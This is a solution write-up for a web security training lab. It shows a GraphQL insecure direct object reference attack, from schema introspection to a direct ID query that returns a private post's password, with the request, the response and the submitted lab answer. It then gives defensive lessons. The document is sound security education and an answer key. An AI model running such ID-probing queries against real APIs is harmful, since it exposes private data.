# Lab: Accessing private GraphQL posts

- **Lab Name:** Accessing private GraphQL posts
- **Vulnerability Type:** GraphQL API — insecure direct object reference (IDOR) via unsanitized query arguments
- **Difficulty:** Apprentice
- **Status:** SOLVED 28 Nov 2026 (banner verified)
- **Instance:** https://0a3200d40409c3f080ff8f1500e800ff.web-security-academy.net/
- **Endpoint:** `POST /graphql/v1`

## Solution

1. The blog loads its posts through `POST /graphql/v1`. The public list
   (`getAllBlogPosts`) shows every post except one — post `id` 3 is missing,
   which means a hidden (private) post exists.
2. Introspection (aliased `__type` queries — the root types are lowercase
   `query`/`mutation`) shows the queries `getBlogPost(id: Int!)` and
   `getAllBlogPosts`, and the `BlogPost` type has a `postPassword` field:
   `id, image, title, author, date, summary, paragraphs, isPrivate, postPassword`.
3. Query the hidden post directly by ID, asking for its password field:

   ```json
   POST /graphql/v1
   {"query": "query{getBlogPost(id:3){id title isPrivate postPassword}}"}
   ```

   Response:

   ```json
   {"data": {"getBlogPost": {"id": 3, "title": "Say It With Flowers - Or Maybe Not",
   "isPrivate": true, "postPassword": "bpebasz6pvzm5dba3je18q6v0ep9e4mg"}}}
   ```

4. Submit the `postPassword` value as the solution:
   `POST /submitSolution` (form-urlencoded `answer=bpebasz6pvzm5dba3je18q6v0ep9e4mg`)
   → `{"correct":true}` — "Congratulations, you solved the lab!" banner verified.

## Practical Explanation

GraphQL queries that take an object ID as an argument are just as exposed to
IDOR as REST endpoints. The list query only returned public posts, but nothing
stopped the `getBlogPost` query from returning a private post when asked for
it by ID — the API trusted the argument and never checked whether the caller
was allowed to see that post. Introspection made the attack trivial: it listed
the `postPassword` field, which the front end never requests for public posts.

## Lessons Learned

- A missing sequential ID in a list response is a strong hint that a hidden
  object exists — try fetching it directly by ID.
- Introspection (`__schema` / `__type`) discloses the full schema, including
  fields the UI never shows. Disable it in production.
- Sensitive fields (passwords, tokens) must never be part of a type that
  unauthenticated callers can query, even if the UI does not display them.
